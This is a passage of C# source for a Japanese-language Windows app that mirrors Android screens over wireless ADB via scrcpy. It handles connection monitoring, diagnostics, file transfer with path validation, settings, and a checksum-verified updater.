            try { using (TcpClient c = new TcpClient()) { IAsyncResult ar = c.BeginConnect(ip, port, null, null); using (ar.AsyncWaitHandle) { if (!ar.AsyncWaitHandle.WaitOne(900, false)) return false; c.EndConnect(ar); return c.Connected; } } } catch { return false; }
        }

        private VideoProfile GetProfile(string endpoint)
        {
            string mode = ReadCombo(qualityBox);
            if (mode == "高画質") return new VideoProfile { Name = mode, MaxSize = "1920", MaxFps = "60", BitRate = "8M" };
            if (mode == "低遅延") return new VideoProfile { Name = mode, MaxSize = "1024", MaxFps = "30", BitRate = "2M" };
            if (mode == "標準") return new VideoProfile { Name = mode, MaxSize = "1280", MaxFps = "30", BitRate = "4M" };
            double speed = MeasureAdbReceiveMbps(endpoint);
            if (speed <= 0) return new VideoProfile { Name = "自動→標準（測定不可）", MaxSize = "1280", MaxFps = "30", BitRate = "4M" };
            if (speed < 3) return new VideoProfile { Name = "自動→低遅延", MaxSize = "1024", MaxFps = "30", BitRate = "2M" };
            if (speed < 8) return new VideoProfile { Name = "自動→標準", MaxSize = "1280", MaxFps = "30", BitRate = "4M" };
            return new VideoProfile { Name = "自動→高画質", MaxSize = "1920", MaxFps = "60", BitRate = "8M" };
        }

        private double MeasureAdbReceiveMbps(string endpoint)
        {
            string id = Guid.NewGuid().ToString("N"); string local = Path.Combine(Path.GetTempPath(), "Bridge-speed-" + id + ".bin"); string received = Path.Combine(Path.GetTempPath(), "Bridge-speed-rx-" + id + ".bin"); string remote = "/data/local/tmp/bridge-speed-" + id + ".bin";
            try
            {
                byte[] bytes = new byte[1048576]; using (RandomNumberGenerator rng = RandomNumberGenerator.Create()) rng.GetBytes(bytes); File.WriteAllBytes(local, bytes);
                ProcessResult push = Adb("-s", endpoint, "push", local, remote); if (push.ExitCode != 0) return 0;
                Stopwatch sw = Stopwatch.StartNew(); ProcessResult pull = Adb("-s", endpoint, "pull", remote, received); sw.Stop();
                FileInfo f = new FileInfo(received); if (pull.ExitCode != 0 || !f.Exists || f.Length != bytes.Length || sw.Elapsed.TotalSeconds <= 0) return 0;
                double mbps = (f.Length * 8.0 / 1000000.0) / sw.Elapsed.TotalSeconds; Log("自動画質の端末→PC受信速度測定を完了しました。"); return mbps;
            }
            catch (Exception ex) { Log("自動画質の受信速度測定に失敗: " + ex.Message); return 0; }
            finally { try { Adb("-s", endpoint, "shell", "rm", "-f", remote); } catch { } try { if (File.Exists(local)) File.Delete(local); if (File.Exists(received)) File.Delete(received); } catch { } }
        }

        private bool StartScrcpy(string endpoint)
        {
            if (ownScrcpy != null)
            {
                try { ownScrcpy.Refresh(); if (!ownScrcpy.HasExited) { if (currentEndpoint == endpoint) return true; ownScrcpy.CloseMainWindow(); if (!ownScrcpy.WaitForExit(1500)) ownScrcpy.Kill(); } } catch { }
                ownScrcpy = null;
            }
            try
            {
                VideoProfile p = GetProfile(endpoint); List<string> args = new List<string> { "--serial", endpoint, "--max-size", p.MaxSize, "--max-fps", p.MaxFps, "--video-bit-rate", p.BitRate, "--no-audio", "--window-title", "Android画面" };
                if (!ReadChecked(clipboardBox)) args.Add("--no-clipboard-autosync");
                ProcessStartInfo info = new ProcessStartInfo(scrcpy, JoinArgs(args.ToArray())) { WorkingDirectory = toolDir, UseShellExecute = false, CreateNoWindow = true, WindowStyle = ProcessWindowStyle.Hidden };
                ownScrcpy = Process.Start(info); if (ownScrcpy == null) return false; currentEndpoint = endpoint; Log("画質設定: " + p.Name + " / " + p.MaxSize + "px・" + p.MaxFps + "fps・" + p.BitRate);
                Thread.Sleep(600); ownScrcpy.Refresh(); if (!ownScrcpy.HasExited) { ShowClipboardHint(ownScrcpy); return true; }
                Log("画面表示がすぐに終了しました。"); return false;
            }
            catch (Exception ex) { Log("画面表示の起動エラー: " + ex.Message); return false; }
        }

        private void Disconnect()
        {
            reconnectArmed = false; Log("手動切断: 自動再接続を停止しました。");
            try { if (ownScrcpy != null && !ownScrcpy.HasExited) { ownScrcpy.CloseMainWindow(); if (!ownScrcpy.WaitForExit(2500)) ownScrcpy.Kill(); } } catch { }
            ownScrcpy = null; string ip = ReadText(ipBox).Trim(); string port = ReadText(portBox).Trim();
            if (ValidIPv4(ip) && ValidPort(port)) { ProcessResult r = Adb("disconnect", ip + ":" + port); Log("adb disconnect: " + r.Text); SetStatus("切断しました。自動再接続は停止中です。", "info"); }
            else SetStatus("画面表示を終了しました。自動再接続は停止中です。", "info");
            HideHint();
        }

        private void MonitorConnection()
        {
            string ip = ReadText(ipBox).Trim(); string port = ReadText(portBox).Trim();
            if (!ValidIPv4(ip)) { SetIndicator(tcpValue, "IPv4入力待ち", "warn"); SetIndicator(adbValue, "未接続", "info"); SetIndicator(scrcpyValue, "停止中", "info"); return; }
            int active = GetExistingAdbPort(ip);
            bool scrcpyActive = ownScrcpy != null && !ownScrcpy.HasExited;
            SetIndicator(scrcpyValue, scrcpyActive ? "起動中" : "停止中", scrcpyActive ? "ok" : "info");
            if (active > 0)
            {
                SetText(portBox, active.ToString()); currentEndpoint = ip + ":" + active; SetIndicator(tcpValue, "接続中", "ok"); SetIndicator(adbValue, "device", "ok");
                lastHadLink = true; missCount = 0; SetStatus(scrcpyActive ? "接続中: " + currentEndpoint + " / 画面表示中" : "ADB接続中: " + currentEndpoint + " / 画面表示は停止中", scrcpyActive ? "ok" : "warn"); return;
            }
            missCount++; SetIndicator(adbValue, "未接続", "info");
            int userPort; if (Int32.TryParse(port, out userPort) && ValidPort(port)) SetIndicator(tcpValue, TestTcp(ip, userPort) ? "到達可能" : "未接続", TestTcp(ip, userPort) ? "ok" : "warn"); else SetIndicator(tcpValue, "ポート入力待ち", "info");
            if (lastHadLink) { lastHadLink = false; SetStatus(reconnectArmed && ReadChecked(reconnectBox) ? "接続が切れています。自動再接続を試します。" : "接続が切れています。接続ボタンから再接続してください。", "warn"); Log("ADB TCP接続が切れました。"); }
            if (!reconnectArmed || !ReadChecked(reconnectBox) || missCount < 2) return;
            DateTime now = DateTime.Now;
            if ((now - lastMdns).TotalSeconds >= 30) { lastMdns = now; int next = FindMdnsPort(ip); if (next > 0 && next != userPort) { SetText(portBox, next.ToString()); lastReconnect = now; Log("mDNSで新しい接続用ポートを検出しました。"); ConnectAndLaunch(); return; } }
            if (ValidPort(port) && (now - lastReconnect).TotalSeconds >= 15) { lastReconnect = now; Log("自動再接続を試行します。"); ConnectAndLaunch(); }
        }

        private void RunDiagnostics()
        {
            string ip = ReadText(ipBox).Trim(); string portText = ReadText(portBox).Trim();
            if (!ValidIPv4(ip)) { SetStatus("診断する接続先IPv4アドレスを入力してください。", "error"); return; }
            List<string> lines = new List<string>(); SetStatus("mDNS・TCP・ADB・画面表示を順に診断中...", "info");
            List<Endpoint> mdns = GetMdnsTargets(); Endpoint match = mdns.Find(delegate(Endpoint e) { return e.Ip == ip; });
            if (match != null) { if (match.Port > 0) { portText = match.Port.ToString(); SetText(portBox, portText); } lines.Add("mDNS: Androidの接続サービスを検出しました。"); }
            else lines.Add("mDNS: 未検出。同じLAN・ワイヤレスデバッグを確認してください。");
            if (!ValidPort(portText)) { int p = FindMdnsPort(ip); if (p > 0) { portText = p.ToString(); SetText(portBox, portText); } }
            bool tcp = ValidPort(portText) && TestTcp(ip, Int32.Parse(portText)); lines.Add("TCP接続: " + (tcp ? "到達可能" : ValidPort(portText) ? "応答なし" : "ポート未確認"));
            string endpoint = ip + ":" + portText; bool authorized = false;
            if (tcp)
            {
                ProcessResult con = Adb("connect", endpoint); ProcessResult state = Adb("-s", endpoint, "get-state");
                authorized = state.ExitCode == 0 && state.Text.Trim() == "device";
                lines.Add("ADB認証: " + (authorized ? "承認済み" : state.Text.IndexOf("unauthorized", StringComparison.OrdinalIgnoreCase) >= 0 ? "未承認" : state.Text.IndexOf("offline", StringComparison.OrdinalIgnoreCase) >= 0 ? "offline" : "確認できません"));
                if (authorized) { currentEndpoint = endpoint; reconnectArmed = true; lastHadLink = true; SaveRecentDevice(GetModelName(endpoint), ip, Int32.Parse(portText)); }
            }
            else lines.Add("ADB認証: TCP到達前のため未確認");
            bool screen = authorized && StartScrcpy(endpoint); lines.Add("画面表示: " + (screen ? "起動しました" : authorized ? "起動できません" : "ADB認証前のため未確認"));
            ShowMessage(this, "接続診断結果\r\n\r\n" + String.Join("\r\n\r\n", lines.ToArray()), "Bridge 接続診断", MessageBoxButtons.OK, MessageBoxIcon.Information);
            SetStatus("診断完了。結果と対処案を確認してください。", authorized ? "ok" : "warn");
        }

        private void ShowPairingGuide()
        {
            string cmd = "\"" + adb + "\" pair <Android表示のIP>:<ペア設定用ポート>";
            string text = "Android 11以降で使える一般例です。メーカーやOSバージョンにより画面名・配置は異なります。\r\nPCとAndroidを同じLANに接続してください。\r\n\r\n1. 設定→デバイス情報/端末情報→ビルド番号を7回タップし、開発者向けオプションを有効にします。\r\n2. 開発者向けオプション→ワイヤレスデバッグをONにします。\r\n3. 「ペア設定コードによるデバイスのペア設定」を開き、表示されたIP・ペア設定用ポート・コードを確認します。\r\n4. Windowsのコマンドプロンプトで実行します。\r\n" + cmd + "\r\n5. 表示されたコードを入力し、Bridgeで自動検出または接続を行います。\r\n\r\nペア設定用ポートと接続用ポートは別です。接続用ポートはAndroid画面の値を使ってください。";
            MessageBox.Show(this, text, "無線ペア設定", MessageBoxButtons.OK, MessageBoxIcon.Information);
        }

        private void SendFile()
        {
            if (offline || busy) return;
            string ip = ReadText(ipBox).Trim(); string port = ReadText(portBox).Trim();
            if (!ValidIPv4(ip) || !ValidPort(port)) { SetStatus("ファイル転送には有効なIPとポートが必要です。先に接続してください。", "warn"); return; }
            string endpoint = ip + ":" + port;
            using (OpenFileDialog file = new OpenFileDialog())
            {
                file.Title = "Androidへ送るファイルを選択"; file.CheckFileExists = true; file.Multiselect = false;
                if (file.ShowDialog(this) != DialogResult.OK) return;
                string destination = ChooseDestination(settings.RecentTransferDestinations != null && settings.RecentTransferDestinations.Length > 0 ? settings.RecentTransferDestinations[0] : "/sdcard/Download");
                if (String.IsNullOrEmpty(destination)) return;
                string remote = destination.TrimEnd('/') + "/" + Path.GetFileName(file.FileName);
                DialogResult confirm = MessageBox.Show(this, "次のファイルをAndroidへ転送しますか？\r\n\r\n" + file.FileName + "\r\n保存先: " + remote + "\r\n同名ファイルがある場合は置き換えられる可能性があります。", "ファイル転送の確認", MessageBoxButtons.YesNo, MessageBoxIcon.Question);
                if (confirm != DialogResult.Yes) return;
                string localPath = file.FileName;
                RunAsync("ファイル転送", delegate { ProcessResult state = Adb("-s", endpoint, "get-state"); if (state.ExitCode != 0 || state.Text.Trim() != "device") { SetStatus("ファイル転送には無線接続とADB認証が必要です。", "warn"); return; } TransferWithRetry(endpoint, localPath, destination, remote); });
            }
        }

        private string ChooseDestination(string suggested)
        {
            using (Form f = new Form())
            {
                f.Text = "Androidの保存先"; f.StartPosition = FormStartPosition.CenterParent; f.FormBorderStyle = FormBorderStyle.FixedDialog; f.MaximizeBox = false; f.MinimizeBox = false; f.ClientSize = new Size(570, 150); f.Font = Font;
                f.Controls.Add(new Label { Text = "保存するフォルダー（例: /sdcard/Download）", Location = new Point(18, 16), Size = new Size(520, 24) });
                ComboBox combo = new ComboBox { Location = new Point(18, 47), Size = new Size(525, 28), DropDownStyle = ComboBoxStyle.DropDown };
                if (settings.RecentTransferDestinations != null) foreach (string d in settings.RecentTransferDestinations) combo.Items.Add(d); combo.Text = suggested; f.Controls.Add(combo);
                Button ok = new Button { Text = "この保存先", Location = new Point(350, 99), Size = new Size(100, 32), DialogResult = DialogResult.OK }; Button cancel = new Button { Text = "キャンセル", Location = new Point(460, 99), Size = new Size(82, 32), DialogResult = DialogResult.Cancel };
                f.Controls.Add(ok); f.Controls.Add(cancel); f.AcceptButton = ok; f.CancelButton = cancel;
                if (f.ShowDialog(this) != DialogResult.OK) return null; return NormalizeRemoteDir(combo.Text);
            }
        }

        private static string NormalizeRemoteDir(string value)
        {
            if (String.IsNullOrWhiteSpace(value)) return null; value = value.Trim().Replace('\\', '/');
            if (!Regex.IsMatch(value, @"^/(?:sdcard|storage/emulated/0)(?:/[\p{L}\p{N} ._-]+)*/?$")) return null;
            if (value.Split('/').Length < 3 || value.Contains("..")) return null;
            return value.TrimEnd('/');
        }

        private void TransferWithRetry(string endpoint, string local, string destination, string remote)
        {
            int attempt = 1; ProcessResult result = null;
            while (true)
            {
                SetStatus(attempt == 1 ? "Androidへ転送中..." : "Androidへ転送中（再試行 " + attempt + "）", "info");
                SetProgress(0, true, true);
                ProcessResult mkdir = Adb("-s", endpoint, "shell", "mkdir", "-p", destination);
                result = mkdir.ExitCode == 0 ? PushWithProgress(endpoint, local, remote) : mkdir;
                if (result.ExitCode == 0) break;
                Log("ファイル転送に失敗しました（試行 " + attempt + "）。");
                DialogResult retry = (DialogResult)Invoke(new Func<DialogResult>(delegate { return MessageBox.Show(this, "ファイル転送に失敗しました。接続と保存先の空き容量を確認して再試行しますか？\r\n\r\n" + (result.Text.Length > 500 ? result.Text.Substring(0, 500) : result.Text), "ファイル転送の再試行", MessageBoxButtons.YesNo, MessageBoxIcon.Warning); }));
                if (retry != DialogResult.Yes) break; attempt++;
            }
            if (result != null && result.ExitCode == 0) { AddRecentDestination(destination); SetProgress(100, true, false); SetStatus("転送完了: " + Path.GetFileName(local) + " → " + destination, "ok"); Log("ファイル転送が完了しました。"); }
            else SetStatus("ファイル転送に失敗しました。接続と保存先を確認してください。", "error");
            SetProgress(0, false, false);
        }

        private ProcessResult PushWithProgress(string endpoint, string local, string remote)
        {
            StringBuilder text = new StringBuilder(); ProcessResult r = new ProcessResult { ExitCode = 1, Text = String.Empty };
            using (Process p = new Process())
            {
                p.StartInfo = new ProcessStartInfo(adb, JoinArgs(new string[] { "-s", endpoint, "push", local, remote })) { WorkingDirectory = toolDir, UseShellExecute = false, CreateNoWindow = true, WindowStyle = ProcessWindowStyle.Hidden, RedirectStandardOutput = true, RedirectStandardError = true };
                p.OutputDataReceived += delegate(object s, DataReceivedEventArgs e) { if (e.Data != null) { lock (text) text.AppendLine(e.Data); ParseProgress(e.Data); } };
                p.ErrorDataReceived += delegate(object s, DataReceivedEventArgs e) { if (e.Data != null) { lock (text) text.AppendLine(e.Data); ParseProgress(e.Data); } };
                p.Start(); p.BeginOutputReadLine(); p.BeginErrorReadLine(); p.WaitForExit();
                r.ExitCode = p.ExitCode; lock (text) r.Text = text.ToString();
            }
            return r;
        }

        private void ParseProgress(string line)
        {
            Match m = Regex.Match(line ?? String.Empty, @"\[\s*(?<p>\d{1,3})%\]"); int p;
            if (m.Success && Int32.TryParse(m.Groups["p"].Value, out p)) { SetProgress(Math.Max(0, Math.Min(100, p)), true, false); SetStatus("Androidへ転送中: " + p + "%", "info"); }
        }

        private void SetProgress(int value, bool visible, bool marquee)
        {
            if (IsDisposed || transferProgress == null) return;
            if (InvokeRequired) { try { BeginInvoke(new Action<int, bool, bool>(SetProgress), value, visible, marquee); } catch { } return; }
            transferProgress.Visible = visible; transferProgress.Style = marquee ? ProgressBarStyle.Marquee : ProgressBarStyle.Continuous; if (!marquee) transferProgress.Value = Math.Max(transferProgress.Minimum, Math.Min(transferProgress.Maximum, value));
        }

        private void LoadSettings()
        {
            loadingSettings = true;
            try
            {
                if (File.Exists(settingsPath)) settings = json.Deserialize<BridgeSettings>(File.ReadAllText(settingsPath, Encoding.UTF8)) ?? new BridgeSettings();
                if (String.IsNullOrWhiteSpace(settings.LogDirectory) || !Path.IsPathRooted(settings.LogDirectory)) settings.LogDirectory = dataDir;
                logDir = settings.LogDirectory; logFile = Path.Combine(logDir, "Bridge.log");
                clipboardBox.Checked = settings.ClipboardSync;
                if (settings.RecentTransferDestinations == null || settings.RecentTransferDestinations.Length == 0) settings.RecentTransferDestinations = new string[] { "/sdcard/Download" };
                List<string> valid = new List<string>(); foreach (string d in settings.RecentTransferDestinations) { string n = NormalizeRemoteDir(d); if (n != null && !valid.Contains(n) && valid.Count < 8) valid.Add(n); }
                settings.RecentTransferDestinations = valid.Count == 0 ? new string[] { "/sdcard/Download" } : valid.ToArray();
            }
            catch { settings = new BridgeSettings(); logDir = dataDir; logFile = Path.Combine(logDir, "Bridge.log"); }
            finally { loadingSettings = false; }
        }

        private bool SaveSettings()
        {
            if (offline) return false;
            try { Directory.CreateDirectory(dataDir); settings.LogDirectory = logDir; File.WriteAllText(settingsPath, json.Serialize(settings), new UTF8Encoding(false)); return true; }
            catch (Exception ex) { Log("設定を保存できません: " + ex.Message); return false; }
        }

        private void AddRecentDestination(string destination)
        {
            List<string> list = new List<string>(); list.Add(destination); if (settings.RecentTransferDestinations != null) foreach (string d in settings.RecentTransferDestinations) if (d != destination && list.Count < 8) list.Add(d); settings.RecentTransferDestinations = list.ToArray(); SaveSettings();
        }

        private void SaveRecentDevice(string name, string ip, int port)
        {
            if (!ValidIPv4(ip) || !ValidPort(port.ToString())) return;
            recent = new RecentDevice { Name = String.IsNullOrWhiteSpace(name) ? "Android端末" : name.Trim(), IP = ip, Port = port, LastUsed = DateTime.Now.ToString("o") };
            try { Directory.CreateDirectory(dataDir); File.WriteAllText(recentDevicePath, json.Serialize(recent), new UTF8Encoding(false)); } catch (Exception ex) { Log("最近の接続先を保存できません: " + ex.Message); }
            UpdateRecentLabel();
        }

        private void LoadRecentDevice()
        {
            try { if (File.Exists(recentDevicePath)) { recent = json.Deserialize<RecentDevice>(File.ReadAllText(recentDevicePath, Encoding.UTF8)); if (recent != null && ValidIPv4(recent.IP) && ValidPort(recent.Port.ToString())) { ipBox.Text = recent.IP; portBox.Text = recent.Port.ToString(); UpdateRecentLabel(); return; } } }
            catch (Exception ex) { Log("最近の接続先を読み込めません: " + ex.Message); }
            UpdateRecentLabel();
        }

        private void UpdateRecentLabel()
        {
            if (recentLabel != null && recentLabel.InvokeRequired) { try { recentLabel.BeginInvoke(new Action(UpdateRecentLabel)); } catch { } return; }
            if (recentLabel == null) return; recentLabel.Text = recent == null ? "最近の接続: なし" : "最近の接続: " + recent.Name + "  |  " + ScrubIp(recent.IP) + ":" + recent.Port;
        }

        private void ChangeLogDirectory()
        {
            using (FolderBrowserDialog d = new FolderBrowserDialog())
            {
                d.Description = "ログファイルの保存先を選択してください。"; d.ShowNewFolderButton = true; if (Directory.Exists(logDir)) d.SelectedPath = logDir;
                if (d.ShowDialog(this) != DialogResult.OK) return;
                try { string previous = logDir; logDir = Path.GetFullPath(d.SelectedPath); Directory.CreateDirectory(logDir); logFile = Path.Combine(logDir, "Bridge.log"); if (!SaveSettings()) { logDir = previous; logFile = Path.Combine(previous, "Bridge.log"); throw new IOException("設定を保存できませんでした。"); } Log("ログ保存先を変更しました。既存ログは移動していません。"); MessageBox.Show(this, "ログ保存先を変更しました。既存のログは移動せず、以降のログを新しい場所に保存します。", "Bridge", MessageBoxButtons.OK, MessageBoxIcon.Information); }
                catch (Exception ex) { MessageBox.Show(this, "ログ保存先を変更できませんでした。\r\n\r\n" + ex.Message, "Bridge", MessageBoxButtons.OK, MessageBoxIcon.Error); }
            }
        }

        private void ShowAbout()
        {
            using (Form f = new Form())
            {
                f.Text = "Bridge バージョン情報"; f.StartPosition = FormStartPosition.CenterParent; f.FormBorderStyle = FormBorderStyle.FixedDialog; f.MaximizeBox = false; f.MinimizeBox = false; f.ShowInTaskbar = false; f.ClientSize = new Size(500, 380); f.Font = Font; f.BackColor = Color.White;
                Panel banner = new Panel { Location = new Point(0, 0), Size = new Size(500, 88), BackColor = Navy }; f.Controls.Add(banner);
                banner.Controls.Add(new Label { Text = "Bridge", Location = new Point(24, 14), Size = new Size(380, 40), Font = new Font("Meiryo UI", 22F, FontStyle.Bold), ForeColor = Ink });
                banner.Controls.Add(new Label { Text = "バージョン " + Program.Version, Location = new Point(27, 53), Size = new Size(300, 22), ForeColor = Muted });
                f.Controls.Add(new Label { Text = "Androidの画面表示・操作を行うWindowsアプリです。\r\n同一LANではmDNSで接続先のIPv4とポートを検出します。", Location = new Point(24, 103), Size = new Size(450, 42), ForeColor = Ink });
                f.Controls.Add(new Label { Text = "お問い合わせ", Location = new Point(24, 160), Size = new Size(110, 22), ForeColor = Muted });
                string contactAddress = ContactAddress;
                LinkLabel contact = new LinkLabel { Text = contactAddress, Location = new Point(140, 160), Size = new Size(290, 22) };
                contact.LinkClicked += delegate { try { Process.Start("mailto:" + contactAddress); } catch { MessageBox.Show("メールアプリを起動できませんでした。", "Bridge"); } };
                f.Controls.Add(contact);
                f.Controls.Add(new Label { Text = "更新状況", Location = new Point(24, 195), Size = new Size(110, 22), ForeColor = Muted });
                versionStatus = new Label { Text = "未確認", Location = new Point(140, 195), Size = new Size(330, 22), ForeColor = Ink }; f.Controls.Add(versionStatus);
                Button update = NewButton("更新を確認", 24, 226, 132, 34, Color.FromArgb(231, 247, 244), Color.FromArgb(18, 143, 128)); update.Click += delegate { RunAsync("更新確認", delegate { CheckUpdates(f); }); }; f.Controls.Add(update);
                f.Controls.Add(new Label { Text = "同梱コンポーネントの著作権表示と利用条件はライセンス文書に記載されています。", Location = new Point(24, 274), Size = new Size(450, 34), ForeColor = Muted });
                Button license = NewButton("ライセンスを開く", 24, 324, 150, 34, Color.FromArgb(239, 243, 249), Ink); license.Click += delegate { try { Process.Start(Path.Combine(toolDir, "LICENSE.txt")); } catch { MessageBox.Show("ライセンス文書を開けませんでした。", "Bridge"); } }; f.Controls.Add(license);
                Button close = NewButton("閉じる", 374, 324, 96, 34, Color.FromArgb(239, 243, 249), Ink); close.DialogResult = DialogResult.OK; f.Controls.Add(close); f.AcceptButton = close;
                f.ShowDialog(this); versionStatus = null;
            }
        }

        private void CheckUpdates(Form owner)
        {
            SetVersionStatus("更新情報を確認しています...");
            try
            {
                ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;
                HttpWebRequest request = (HttpWebRequest)WebRequest.Create(UpdateApi); request.UserAgent = "Bridge-Windows-Updater"; request.Accept = "application/vnd.github+json"; request.Timeout = 20000;
                string body; using (HttpWebResponse response = (HttpWebResponse)request.GetResponse()) using (StreamReader reader = new StreamReader(response.GetResponseStream())) body = reader.ReadToEnd();
                Dictionary<string, object> release = json.Deserialize<Dictionary<string, object>>(body);
                string tag = Convert.ToString(release["tag_name"]).TrimStart('v', 'V'); Version latest, current;
                if (!Version.TryParse(tag, out latest) || !Version.TryParse(Program.Version, out current)) throw new InvalidDataException("更新情報のバージョン表記を確認できません。");
                if (latest <= current) { SetVersionStatus("最新です（" + Program.Version + "）"); ShowMessage(owner, "Bridgeは最新です。現在のバージョン: " + Program.Version, "Bridgeの更新", MessageBoxButtons.OK, MessageBoxIcon.Information); return; }
                ArrayList assets = (ArrayList)release["assets"]; string setupName = "Bridge-Setup-" + tag + ".exe"; string checksumName = "SHA256SUMS.txt"; string setupUrl = null, checksumUrl = null;
                foreach (object obj in assets) { Dictionary<string, object> asset = (Dictionary<string, object>)obj; string n = Convert.ToString(asset["name"]); string url = Convert.ToString(asset["browser_download_url"]); if (n == setupName) setupUrl = SafeGithubUrl(url); if (n == checksumName) checksumUrl = SafeGithubUrl(url); }
                if (setupUrl == null || checksumUrl == null) throw new InvalidDataException("最新リリースにインストーラーまたはSHA-256一覧がありません。");
                SetVersionStatus("新しいバージョンがあります（" + tag + "）");
                if (ShowMessage(owner, "Bridge " + tag + " が利用できます。インストーラーをダウンロードし、SHA-256を検証して更新しますか？", "Bridgeの更新", MessageBoxButtons.YesNo, MessageBoxIcon.Question) != DialogResult.Yes) return;
                string install = null; using (RegistryKey k = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Uninstall\Bridge")) if (k != null) install = Convert.ToString(k.GetValue("InstallLocation"));
                if (String.IsNullOrWhiteSpace(install) || !File.Exists(Path.Combine(install, "Bridge.exe"))) { ShowMessage(owner, "自動更新にはWindowsインストーラー版が必要です。", "Bridgeの更新", MessageBoxButtons.OK, MessageBoxIcon.Information); return; }
                string temp = Path.Combine(Path.GetTempPath(), "BridgeUpdate-" + Guid.NewGuid().ToString("N")); Directory.CreateDirectory(temp);
                string setupPath = Path.Combine(temp, setupName); string sumsPath = Path.Combine(temp, checksumName);
                using (WebClient wc = new WebClient()) { wc.Headers["User-Agent"] = "Bridge-Windows-Updater"; wc.DownloadFile(setupUrl, setupPath); wc.DownloadFile(checksumUrl, sumsPath); }
                string expected = null; foreach (string line in File.ReadAllLines(sumsPath)) { Match m = Regex.Match(line, @"^(?<hash>[A-Fa-f0-9]{64})\s+\*?(?<file>.+)$"); if (m.Success && m.Groups["file"].Value.Trim() == setupName) expected = m.Groups["hash"].Value; }
                if (expected == null) throw new InvalidDataException("SHA-256一覧にインストーラーの検証情報がありません。");
                string actual; using (SHA256 sha = SHA256.Create()) using (FileStream fs = File.OpenRead(setupPath)) actual = BitConverter.ToString(sha.ComputeHash(fs)).Replace("-", "");
                if (!String.Equals(expected, actual, StringComparison.OrdinalIgnoreCase)) throw new InvalidDataException("インストーラーのSHA-256検証に失敗しました。");
                Process.Start(new ProcessStartInfo(setupPath, "/update " + QuoteArg(install) + " /waitpid " + Process.GetCurrentProcess().Id) { UseShellExecute = true }); SetVersionStatus("更新を開始しました（" + tag + "）"); try { BeginInvoke(new Action(delegate { Close(); })); } catch { }
            }
            catch (WebException ex)
            {
                HttpWebResponse response = ex.Response as HttpWebResponse;
                if (response != null && response.StatusCode == HttpStatusCode.NotFound) { SetVersionStatus("公開更新はありません。"); ShowMessage(owner, "現在利用できる公開更新はありません。", "Bridgeの更新", MessageBoxButtons.OK, MessageBoxIcon.Information); }
                else { SetVersionStatus("更新情報を取得できませんでした。"); ShowMessage(owner, "更新情報を取得できませんでした。ネットワーク接続を確認してください。\r\n\r\n" + ex.Message, "Bridgeの更新", MessageBoxButtons.OK, MessageBoxIcon.Warning); }
            }
            catch (Exception ex) { SetVersionStatus("更新を開始できませんでした。"); ShowMessage(owner, "更新を開始できませんでした。\r\n\r\n" + ex.Message, "Bridgeの更新", MessageBoxButtons.OK, MessageBoxIcon.Error); }
        }

        private static string SafeGithubUrl(string value)
        {
            Uri u, source;
            if (!Uri.TryCreate(value, UriKind.Absolute, out u) || u.Scheme != Uri.UriSchemeHttps ||
                !Uri.TryCreate(UpdateApi, UriKind.Absolute, out source) ||
                !String.Equals(u.Host, UpdateDownloadHost, StringComparison.OrdinalIgnoreCase)) return null;
            return u.AbsoluteUri;
        }

        private DialogResult ShowMessage(Form owner, string text, string caption, MessageBoxButtons buttons, MessageBoxIcon icon)
        {
            Func<DialogResult> show = delegate { return MessageBox.Show(owner ?? this, text, caption, buttons, icon); };
            if (InvokeRequired) return (DialogResult)Invoke(show);
            return show();
        }

        private void SetVersionStatus(string text)
        {
            if (versionStatus == null || versionStatus.IsDisposed) return;
            if (versionStatus.InvokeRequired) { try { versionStatus.BeginInvoke(new Action<string>(SetVersionStatus), text); } catch { } } else versionStatus.Text = text;
        }

        private void RestartAsAdmin()
        {
            if (offline) return;
            try { ProcessStartInfo i = new ProcessStartInfo(Application.ExecutablePath, "") { UseShellExecute = true, Verb = "runas", WorkingDirectory = root }; Process.Start(i); Log("管理者権限で別の画面を起動しました。"); Close(); }
            catch (Exception ex) { MessageBox.Show(this, ex.Message, "管理者として起動できません", MessageBoxButtons.OK, MessageBoxIcon.Error); }
        }

        private void ShowClipboardHint(Process process)
        {
            if (InvokeRequired) { try { BeginInvoke(new Action<Process>(ShowClipboardHint), process); } catch { } return; }
            if (!ReadChecked(clipboardBox) || process == null) return;
            if (hintForm == null || hintForm.IsDisposed) hintForm = new HintForm();
            hintDeadline = DateTime.Now.AddSeconds(60); hintShown = false; hintForm.Hide(); hintTimer.Start();
        }

        private void UpdateHint()
        {
            try
            {
                if (!ReadChecked(clipboardBox) || ownScrcpy == null || ownScrcpy.HasExited || DateTime.Now > hintDeadline || (hintShown && DateTime.Now > hintVisibleDeadline)) { HideHint(); return; }
                ownScrcpy.Refresh(); IntPtr h = ownScrcpy.MainWindowHandle; if (h == IntPtr.Zero) return;
                if (GetForegroundWindow() != h) { if (hintForm.Visible) hintForm.Hide(); return; }
                RECT rect; if (!GetClientRect(h, out rect)) return; POINT p = new POINT { X = 14, Y = 14 }; if (!ClientToScreen(h, ref p)) return;
                hintForm.Location = new Point(p.X, p.Y); if (!hintForm.Visible) hintForm.Show(); SetWindowPos(hintForm.Handle, new IntPtr(-1), p.X, p.Y, hintForm.Width, hintForm.Height, 0x0050);
                if (!hintShown) { hintShown = true; hintVisibleDeadline = DateTime.Now.AddSeconds(12); }
            }
            catch { HideHint(); }
        }

        private void HideHint() { if (InvokeRequired) { try { BeginInvoke(new Action(HideHint)); } catch { } return; } if (hintTimer != null) hintTimer.Stop(); if (hintForm != null && !hintForm.IsDisposed) hintForm.Hide(); }

        private void ShowFatal(Exception ex)
        {
            if (offline || fatalShown || IsDisposed) return; fatalShown = true;
            string safeError = ScrubDiagnostic(ex == null ? "詳細情報はありません。" : ex.Message);
            string win = Environment.OSVersion.Version.ToString();
            try { using (RegistryKey k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows NT\CurrentVersion")) { if (k != null) { object name = k.GetValue("ProductName"); object display = k.GetValue("DisplayVersion"); object build = k.GetValue("CurrentBuildNumber"); win = Convert.ToString(name) + " " + Convert.ToString(display) + " (build " + Convert.ToString(build) + ")"; } } } catch { }
            win = ScrubDiagnostic(win);
            Dictionary<string, object> payload = new Dictionary<string, object>(); payload["bridge_version"] = Program.Version; payload["windows_version"] = win; payload["failed_stage"] = ScrubDiagnostic(currentStage); payload["error_content"] = safeError;
            string preview = "Bridgeバージョン: " + Program.Version + "\r\nWindowsバージョン: " + win + "\r\n失敗した段階: " + ScrubDiagnostic(currentStage) + "\r\nエラー内容: " + safeError;
            using (Form f = new Form())
            {
